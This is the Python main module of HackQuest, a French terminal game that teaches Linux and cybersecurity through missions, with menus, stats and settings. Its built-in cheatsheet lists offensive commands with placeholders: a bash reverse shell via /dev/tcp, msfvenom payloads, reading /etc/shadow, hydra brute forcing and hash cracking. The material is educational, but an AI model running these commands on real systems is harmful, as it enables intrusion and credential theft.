#!/usr/bin/env python3
"""
HackQuest — Learn Linux & Cybersecurity by doing.
Point d'entrée principal.
"""

import sys
import os

# Ajouter le répertoire courant au path
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from core.player import Player, LEVELS, SaveCorrupted, SAVE_FILE
from core.ui import *
from core.game import show_categories, show_missions, run_mission, _category_of, run_pivot
from core.campaign import play_campaign
from core.registry import ALL_MISSIONS as MISSIONS, count_total_missions


def main_menu(player):
    """Menu principal."""
    while True:
        clear()
        banner()

        current, next_lvl = player.get_level_info()
        _, title, icon = current

        # Stats joueur
        print(f"  {icon} {BOLD}{player.name}{RESET}  —  {CYAN}{title}{RESET}")
        print(f"  XP : {YELLOW}{BOLD}{player.xp}{RESET}", end="")
        if next_lvl:
            nxp, ntitle, _ = next_lvl
            bar = xp_bar(player.xp, nxp, level_xp=current[0])
            print(f"  {bar}  → {ntitle} ({nxp - player.xp} XP)")
        else:
            print(f"  {GREEN}★ NIVEAU MAX ★{RESET}")

        completed_total = len(player.completed_missions)
        total_missions = count_total_missions()
        print(f"  Missions : {GREEN}{completed_total}{RESET}/{total_missions}\n")

        separator()
        print(f"""
  {CYAN}{BOLD}[1]{RESET}  🎮  Jouer — Choisir une mission
  {YELLOW}{BOLD}[R]{RESET}  🔁  Réviser mes points faibles
  {MAGENTA}{BOLD}[2]{RESET}  🎯  Campagne — Opération Nightfall
  {MAGENTA}{BOLD}[3]{RESET}  🕸️   Pivot — Réseau interne multi-cibles
  {CYAN}{BOLD}[4]{RESET}  📊  Mes statistiques
  {CYAN}{BOLD}[5]{RESET}  📖  Guide des commandes (cheatsheet)
  {CYAN}{BOLD}[6]{RESET}  🗺️   Carte de progression
  {CYAN}{BOLD}[7]{RESET}  ⚙️   Paramètres
  {MAGENTA}{BOLD}[T]{RESET}  ✨  Interface v5 (plein écran)
  {DIM}[0]  Quitter{RESET}
""")
        separator()

        choice = prompt("Choix")

        if choice == "1":
            from core.fzf import fzf_available, fuzzy_pick_mission
            if fzf_available() and getattr(player, "fuzzy", True):
                # recherche floue parmi toutes les missions débloquées (aperçu à droite)
                m = fuzzy_pick_mission(player)
                while m:
                    action = run_mission(player, m)
                    if action == "list":
                        m = fuzzy_pick_mission(player)
                    elif action and action != "menu":
                        m = action           # enchaîne la mission suivante
                    else:
                        m = None
            else:
                result = show_categories(player)
                if result:
                    cat_id, cat_data = result
                    # enchaîne les missions : après une réussite, on peut passer
                    # directement à la suivante sans repasser par le menu principal
                    action = show_missions(player, cat_id, cat_data)
                    while action and action != "menu":
                        if action == "list":
                            action = show_missions(player, cat_id, cat_data)
                        else:
                            # la mission suivante peut être dans la catégorie d'après
                            cat_id = _category_of(action["id"]) or cat_id
                            cat_data = MISSIONS[cat_id]
                            action = run_mission(player, action)

        elif choice in ("r", "R", "révision", "revision"):
            run_review(player)

        elif choice in ("t", "T", "v5", "tui"):
            # bascule vers l'interface v5 : on remplace ce processus (même sauvegarde)
            venv_py = os.path.expanduser("~/.hackquest-tui/bin/python")
            py = venv_py if os.path.exists(venv_py) else sys.executable
            player.save()
            try:
                os.execv(py, [py, os.path.abspath(__file__)])
            except OSError as e:
                error(f"Interface v5 indisponible : {e}")
                press_enter()

        elif choice == "2":
            play_campaign(player)

        elif choice == "3":
            run_pivot(player)

        elif choice == "4":
            show_stats(player)

        elif choice == "5":
            show_cheatsheet()

        elif choice == "6":
            show_progress_map(player)

        elif choice == "7":
            show_settings(player)

        elif choice == "0" or choice.lower() == "quit":
            clear()
            print(f"\n{CYAN}  À bientôt, {player.name} ! Continue de hacker ! 🔥{RESET}\n")
            sys.exit(0)


def run_review(player):
    """Révision espacée : rejoue les missions où tu as galéré (échecs + indices),
    les plus coriaces d'abord. Une mission réussie ici sort de la liste."""
    from core.registry import get_mission_by_id
    clear()
    header()
    print(f"{BOLD}  🔁  RÉVISION — tes points faibles{RESET}\n")

    ids = player.tricky_missions()
    missions = [m for m in (get_mission_by_id(i) for i in ids) if m]
    if not missions:
        info("Rien à réviser pour l'instant.")
        print(f"  {DIM}Les missions où tu te trompes ou prends des indices apparaîtront ici,{RESET}")
        print(f"  {DIM}pour que tu puisses les retravailler jusqu'à les maîtriser.{RESET}")
        press_enter()
        return

    print(f"  {len(missions)} mission(s) à revoir, les plus coriaces en premier :\n")
    for m in missions:
        a = player.attempts.get(m["id"], {})
        print(f"   • {BOLD}{m['title']}{RESET}  {DIM}({a.get('fails', 0)} échec(s), {a.get('hints', 0)} indice(s)){RESET}")
    print(f"\n  {DIM}back pour arrêter la révision à tout moment.{RESET}")
    press_enter()

    for m in missions:
        action = run_mission(player, m, chain=False)
        if action == "done":
            # maîtrisée : on la retire des points faibles
            player.attempts.pop(m["id"], None)
            player.save()
        elif action == "abort":
            break

    success("Révision terminée.")
    press_enter()


def show_stats(player):
    """Affiche les stats détaillées du joueur."""
    clear()
    header()
    current, next_lvl = player.get_level_info()
    _, title, icon = current

    print(f"{BOLD}  📊 STATISTIQUES{RESET}\n")

    lines = [
        f"{icon} Nom     : {BOLD}{player.name}{RESET}",
        f"   Rang    : {CYAN}{title}{RESET}",
        f"   XP      : {YELLOW}{player.xp}{RESET}",
    ]
    if next_lvl:
        nxp, ntitle, _ = next_lvl
        lines.append(f"   Prochain: {ntitle} dans {nxp - player.xp} XP")
    lines += [
        f"   Missions: {GREEN}{len(player.completed_missions)}{RESET} complétées",
        f"   Indices : {RED}{player.hints_used}{RESET} utilisés",
    ]

    for line in lines:
        print(f"  {line}")

    # ── Activité : série de jours, difficulté, succès ──
    from core.registry import get_all_missions_flat
    from core.fzf import mission_difficulty
    from core.player import ACHIEVEMENTS
    from core.labs import LABS
    from datetime import date, timedelta

    labs_done = sum(1 for mid in player.completed_missions if mid in LABS)
    tiers = {"Facile": [0, 0], "Moyen": [0, 0], "Difficile": [0, 0], "Expert": [0, 0]}
    for m in get_all_missions_flat():
        _g, lbl, _c = mission_difficulty(m)
        tiers[lbl][1] += 1
        if m["id"] in player.completed_missions:
            tiers[lbl][0] += 1

    fire = " 🔥" if player.streak >= 3 else ""
    print(f"\n  {BOLD}Activité{RESET}")
    print(f"   Série    : {YELLOW}{player.streak} jour(s){RESET}{fire}   {DIM}(record : {player.best_streak}){RESET}")
    print(f"   Labos 💻 : {GREEN}{labs_done}{RESET} missions en vrai shell")

    week = []
    for i in range(6, -1, -1):
        day = (date.today() - timedelta(days=i)).strftime("%Y-%m-%d")
        week.append("▰" if day in player.play_dates else "▱")
    print(f"   7 jours  : {CYAN}{' '.join(week)}{RESET}  {DIM}(▰ = joué){RESET}")

    print(f"\n  {BOLD}Par difficulté{RESET}")
    for lbl in ("Facile", "Moyen", "Difficile", "Expert"):
        d, t = tiers[lbl]
        print(f"   {lbl:<10}: {GREEN}{d}{RESET}/{t}")

    unlocked = [a for a in ACHIEVEMENTS if a[0] in player.achievements]
    print(f"\n  {BOLD}Succès{RESET}  {YELLOW}{len(unlocked)}{RESET}/{len(ACHIEVEMENTS)}")
    for aid, label, desc, _cond in ACHIEVEMENTS:
        if aid in player.achievements:
            print(f"   {label}  {DIM}— {desc}{RESET}")
        else:
            print(f"   {DIM}🔒 {desc}{RESET}")

    from core.registry import ALL_MISSIONS
    if RICH:
        tbl = make_table(title="Détail par catégorie", columns=[
            "Catégorie",
            {"header": "Progression", "justify": "left"},
            {"header": "", "justify": "right"},
        ])
        for cat_id, cat_data in ALL_MISSIONS.items():
            done = sum(1 for m in cat_data["missions"] if m["id"] in player.completed_missions)
            total = len(cat_data["missions"])
            if cat_id in player.unlocked_categories:
                filled = int((done / total) * 20) if total else 0
                bar = f"[ok]{'█' * filled}[/][muted]{'░' * (20 - filled)}[/]"
                tbl.add_row(cat_data["title"], bar, f"{done}/{total}")
            else:
                tbl.add_row(f"[muted]🔒 {cat_data['title']}[/]", "[muted]verrouillé[/]", "")
        print()
        console.print(tbl)
    else:
        print(f"\n{BOLD}  Détail par catégorie :{RESET}\n")
        for cat_id, cat_data in ALL_MISSIONS.items():
            done = sum(1 for m in cat_data["missions"] if m["id"] in player.completed_missions)
            total = len(cat_data["missions"])
            unlocked = cat_id in player.unlocked_categories
            if unlocked:
                filled = int((done / total) * 20) if total else 0
                bar_fill = f"{GREEN}{'█' * filled}{'░' * (20 - filled)}{RESET}"
                print(f"  {cat_data['title']}")
                print(f"    {bar_fill} {done}/{total}\n")
            else:
                print(f"  {DIM}🔒 {cat_data['title']} (verrouillé){RESET}\n")

    press_enter()


def show_cheatsheet():
    """Cheatsheet rapide des commandes Linux et outils cybersécurité."""
    clear()
    header()
    print(f"{BOLD}  📖 CHEATSHEET RAPIDE{RESET}\n")

    sections = {
        "🐧 Navigation & Fichiers": [
            ("pwd",                      "Répertoire courant"),
            ("ls -la",                   "Liste fichiers (détails + cachés)"),
            ("cd <dir> / cd .. / cd ~",  "Changer de répertoire"),
            ("find / -name <file>",      "Chercher un fichier"),
            ("find / -perm -4000",       "Fichiers SUID (privesc)"),
            ("cat / less / head / tail", "Lire un fichier"),
            ("grep -r 'mot' /chemin",    "Chercher un mot récursivement"),
            ("cp / mv / rm / mkdir",     "Gérer fichiers et dossiers"),
            ("chmod / chown",            "Changer permissions / propriétaire"),
            ("tail -f <file>",           "Suivre un fichier en temps réel"),
        ],
        "🔧 Traitement & Filtrage": [
            ("grep -i / -v / -n / -E",   "Chercher (casse / inverse / ligne / regex)"),
            ("cut -d: -f1 /etc/passwd",  "Extraire une colonne"),
            ("awk '{print $1}' file",    "Extraire un champ"),
            ("sed 's/old/new/g' file",   "Remplacer du texte"),
            ("sort | uniq -c | sort -rn","Compter et trier les occurrences"),
            ("wc -l file",               "Compter les lignes"),
            ("| (pipe)",                 "Chaîner des commandes"),
        ],
        "⚙️ Système & Réseau": [
            ("ps aux / top / htop",      "Lister les processus"),
            ("kill -9 <pid>",            "Tuer un processus"),
            ("ss -tulnp / netstat -anp", "Connexions et ports ouverts"),
            ("ip a / ifconfig",          "Interfaces réseau"),
            ("curl -I <url>",            "Entêtes HTTP"),
            ("wget <url>",               "Télécharger un fichier"),
            ("ssh user@ip",              "Connexion SSH"),
            ("scp src user@ip:dst",      "Copier via SSH"),
            ("crontab -l / -e",          "Tâches planifiées"),
            ("sudo -l",                  "Ce qu'on peut faire en sudo"),
        ],
        "🔭 Recon & Scan": [
            ("nmap -sV -T4 <ip>",        "Scan de ports + versions"),
            ("nmap -A -p- <ip>",         "Scan complet (OS, scripts, tous ports)"),
            ("nmap -sU <ip>",            "Scan UDP"),
            ("subfinder -d domain",      "Sous-domaines passifs"),
            ("amass enum -d domain",     "Sous-domaines actifs + passifs"),
            ("theHarvester -d dom -b all","Emails, IPs, sous-domaines"),
            ("sherlock <username>",      "Rechercher un username partout"),
            ("whois <domain>",           "Infos WHOIS domaine"),
            ("dig <domain> ANY",         "Enregistrements DNS"),
            ("dnsrecon -d <domain>",     "Énumération DNS complète"),
        ],
        "🌐 Web": [
            ("gobuster dir -u <url> -w <wl>","Brute force répertoires"),
            ("ffuf -u <url>/FUZZ -w <wl>",   "Fuzzer rapide"),
            ("nikto -h <url>",               "Scanner vulns web"),
            ("sqlmap -u <url> --dbs",        "Injection SQL automatique"),
            ("sqlmap -u <url> --forms --crawl=2","SQLi sur formulaires"),
            ("wpscan --url <url>",           "Scanner WordPress"),
            ("jwt_tool <token> -T",          "Tester/forger un JWT"),
            ("curl -X POST -d 'user=admin'", "Requête POST"),
            ("burpsuite",                    "Proxy d'interception web"),
        ],
        "💥 Exploitation": [
            ("msfconsole",                   "Lancer Metasploit"),
            ("searchsploit <service>",       "Chercher exploit dans ExploitDB"),
            ("msfvenom -p <payload> -f elf", "Générer un payload"),
            ("nc -lvnp <port>",              "Listener netcat"),
            ("python3 -c 'import pty;pty.spawn(\"/bin/bash\")'", "Stabiliser shell"),
            ("bash -i >& /dev/tcp/ip/port 0>&1","Reverse shell bash"),
            ("python3 -m http.server 8080",  "Serveur HTTP rapide"),
        ],
        "🔑 Mots de Passe & Hashes": [
            ("hashid <hash>",               "Identifier le type de hash"),
            ("hashcat -m 0 hash.txt wl",    "Casser MD5"),
            ("hashcat -m 1000 hash.txt wl", "Casser NTLM"),
            ("john hash.txt --wordlist=wl", "Casser avec John"),
            ("hydra -l user -P wl ssh://ip","Brute force SSH"),
            ("hydra -l user -P wl http-post-form","Brute force formulaire web"),
            ("echo 'hash' | base64 -d",     "Décoder Base64"),
            ("openssl enc -d -aes-256-cbc", "Déchiffrer AES"),
        ],
        "🏠 Post-Exploitation": [
            ("sudo -l",                     "Vérifier sudo"),
            ("find / -perm -4000 2>/dev/null","Fichiers SUID"),
            ("cat /etc/crontab",            "Tâches cron"),
            ("cat /etc/passwd",             "Comptes utilisateurs"),
            ("cat /etc/shadow",             "Hashes des mots de passe"),
            ("ss -tulnp",                   "Services en écoute"),
            ("linpeas.sh",                  "Script automatique privesc Linux"),
            ("winpeas.exe",                 "Script automatique privesc Windows"),
            ("history",                     "Historique des commandes"),
        ],
        "🔬 Forensics & Stéganographie": [
            ("exiftool <file>",             "Métadonnées d'un fichier"),
            ("binwalk -e <file>",           "Extraire fichiers embarqués"),
            ("strings <file> | grep flag",  "Chercher des chaînes de texte"),
            ("file <file>",                 "Détecter le vrai type de fichier"),
            ("xxd <file> | head",           "Voir en hexadécimal"),
            ("zsteg <image.png>",           "Stéganographie LSB PNG"),
            ("steghide extract -sf <img>",  "Extraire données cachées"),
            ("tshark -r <file.pcap>",       "Analyser un PCAP"),
            ("volatility3 -f dump windows.pslist","Analyser mémoire RAM"),
        ],
        "🔐 Cryptographie CTF": [
            ("echo 'texte' | base64",       "Encoder en Base64"),
            ("echo 'dGV4dGU=' | base64 -d", "Décoder Base64"),
            ("python3 -c \"print(bytes.fromhex('4865'))\"","Hex → texte"),
            ("python3 -c \"print('texte'.encode().hex())\"","Texte → hex"),
            ("hashcat -m 0 / -m 100 / -m 1000","MD5 / SHA1 / NTLM"),
            ("CyberChef (web)",              "Détection et décodage auto"),
            ("rsactftool.py --publickey ...", "Attaques clés RSA"),
            ("factordb.com",                 "Factorisation de nombres"),
        ],
    }

    from core.fzf import fzf_available, fuzzy_cheatsheet
    if fzf_available():
        print(f"  {DIM}Recherche floue : tape un mot (ex : nmap, base64, suid)…{RESET}\n")
        entries = [(cmd, desc, section)
                   for section, cmds in sections.items() for cmd, desc in cmds]
        fuzzy_cheatsheet(entries)
        return

    for section, cmds in sections.items():
        print(f"\n{CYAN}{BOLD}  {section}{RESET}")
        separator("─", 65)
        for cmd, desc in cmds:
            print(f"  {GREEN}{cmd:<45}{RESET} {DIM}{desc}{RESET}")

    press_enter()


def show_progress_map(player):
    """Affiche la carte de progression complète."""
    clear()
    header()
    print(f"{BOLD}  🗺️  CARTE DE PROGRESSION{RESET}\n")

    from core.registry import ALL_MISSIONS, PROGRESSION_ORDER

    # Groupes visuels
    groups = [
        ("🐧 LINUX FONDAMENTAL", [
            "linux_navigation", "linux_files", "linux_text", "linux_permissions",
            "linux_processes", "linux_network", "linux_archives",
            "linux_system", "linux_scripting", "linux_advanced",
        ]),
        ("🔒 CYBERSÉCURITÉ", [
            "nmap_mastery", "web_recon", "password_attacks", "osint_tools",
            "web_attacks", "exploitation_tools", "post_exploitation",
            "crypto_tools", "forensics_tools", "reverse_engineering",
            "pwn_tools", "network_attacks", "active_directory",
            "wifi_hacking", "jail_utils",
        ]),
    ]

    total_done = len(player.completed_missions)
    total_all  = sum(len(c["missions"]) for c in ALL_MISSIONS.values())

    print(f"  Progression globale : {GREEN}{total_done}{RESET}/{total_all} missions\n")

    for group_name, cat_ids in groups:
        print(f"{CYAN}{BOLD}  ── {group_name} ──{RESET}")
        for cat_id in cat_ids:
            if cat_id not in ALL_MISSIONS:
                continue
            cat = ALL_MISSIONS[cat_id]
            unlocked = cat_id in player.unlocked_categories
            done  = sum(1 for m in cat["missions"] if m["id"] in player.completed_missions)
            total = len(cat["missions"])

            if not unlocked:
                print(f"    {DIM}🔒 {cat['title']}{RESET}")
            elif done == total:
                bar = f"{GREEN}{'█' * 20}{RESET}"
                print(f"    {GREEN}✅{RESET} {BOLD}{cat['title']:<35}{RESET} {bar} {done}/{total}")
            else:
                filled = int((done / total) * 20) if total else 0
                bar = f"{YELLOW}{'█' * filled}{'░' * (20 - filled)}{RESET}"
                print(f"    {YELLOW}⏳{RESET} {cat['title']:<35} {bar} {done}/{total}")
        print()

    press_enter()


def show_settings(player):
    """Paramètres."""
    clear()
    header()
    print(f"{BOLD}  ⚙️  PARAMÈTRES{RESET}\n")
    print(f"  Nom actuel : {CYAN}{player.name}{RESET}")
    state = f"{GREEN}activé{RESET}" if player.sandbox else f"{DIM}désactivé (mode texte){RESET}"
    print(f"  Bac à sable 💻 : {state}")
    from core.fzf import fzf_available
    if fzf_available():
        fstate = f"{GREEN}activé{RESET}" if getattr(player, "fuzzy", True) else f"{DIM}désactivé (menu classique){RESET}"
        print(f"  Recherche floue (fzf) : {fstate}")
    else:
        print(f"  Recherche floue (fzf) : {DIM}fzf non installé — menu classique{RESET}")
    print()
    print(f"  {CYAN}[1]{RESET} Changer de nom")
    print(f"  {RED}[2]{RESET} Réinitialiser la progression")
    print(f"  {CYAN}[3]{RESET} {'Désactiver' if player.sandbox else 'Activer'} le bac à sable")
    if fzf_available():
        print(f"  {CYAN}[4]{RESET} {'Désactiver' if getattr(player, 'fuzzy', True) else 'Activer'} la recherche floue (fzf)")
    print(f"  {DIM}[0]{RESET} Retour\n")

    choice = prompt("Choix")

    if choice == "1":
        new_name = prompt("Nouveau nom")
        if new_name and new_name != "quit":
            player.name = new_name
            player.save()
            success(f"Nom changé en '{new_name}'")
            press_enter()

    elif choice == "2":
        confirm = prompt("Confirme avec 'RESET' pour tout effacer")
        if confirm == "RESET":
            player.xp = 0
            player.level = 0
            player.completed_missions = []
            player.unlocked_categories = ["linux_navigation", "linux_files"]
            player.hints_used = 0
            player.save()
            success("Progression réinitialisée. Tu repars de zéro !")
            press_enter()

    elif choice == "3":
        player.sandbox = not player.sandbox
        player.save()
        success("Bac à sable " + ("activé : les missions 💻 se jouent dans un vrai shell." if player.sandbox
                                  else "désactivé : toutes les missions se jouent en mode texte."))
        press_enter()

    elif choice == "4" and fzf_available():
        player.fuzzy = not getattr(player, "fuzzy", True)
        player.save()
        success("Recherche floue " + ("activée : « Jouer » ouvre le sélecteur fzf." if player.fuzzy
                                       else "désactivée : « Jouer » utilise le menu classique."))
        press_enter()


def first_launch(player):
    """Écran de bienvenue pour le premier lancement."""
    clear()
    banner()
    slow_print(f"{CYAN}  Bienvenue dans HackQuest !{RESET}", delay=0.03)
    slow_print(f"  Tu vas apprendre les commandes Linux et la cybersécurité", delay=0.02)
    slow_print(f"  en vivant des aventures dans le terminal.", delay=0.02)
    print()
    slow_print(f"{YELLOW}  ⚡ Le principe :{RESET}", delay=0.02)
    slow_print(f"  → Chaque mission te raconte une histoire.", delay=0.02)
    slow_print(f"  → Tu dois taper la bonne commande pour avancer.", delay=0.02)
    slow_print(f"  → Tu gagnes des XP et tu débloques de nouveaux niveaux.", delay=0.02)
    slow_print(f"  → Tape 'hint' si tu bloques (coûte 5 XP).", delay=0.02)
    print()
    name = prompt("Entre ton pseudo de hacker :")
    if name and name != "quit":
        player.name = name
    player.save()
    success(f"Bienvenue, {player.name} ! L'aventure commence...")
    press_enter()


def main():
    # Interface v5 (textual) par défaut ; --classic garde l'affichage d'origine.
    if "--classic" not in sys.argv:
        import hqtui
        if hqtui.available():
            return hqtui.run()
    player = Player()
    try:
        is_new = not player.load()
    except SaveCorrupted:
        error(f"Ta sauvegarde {SAVE_FILE} est illisible (et sa copie .bak aussi).")
        print(f"  Elle n'a pas été touchée. Répare-la ou renomme-la pour repartir de zéro.\n")
        sys.exit(1)
    if player.restored_from_backup:
        warning("Sauvegarde abîmée : progression restaurée depuis la copie de secours.")
        player.save()
        press_enter()

    if is_new:
        first_launch(player)
    else:
        clear()
        banner()
        current, _ = player.get_level_info()
        _, title, icon = current
        slow_print(f"  {icon} Bon retour, {CYAN}{BOLD}{player.name}{RESET} ! ({title} — {player.xp} XP)", delay=0.02)
        press_enter()

    main_menu(player)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        # Ctrl+C pendant une animation (en dehors d'une saisie)
        print(f"\n{CYAN}  À bientôt ! Ta progression est sauvegardée.{RESET}\n")
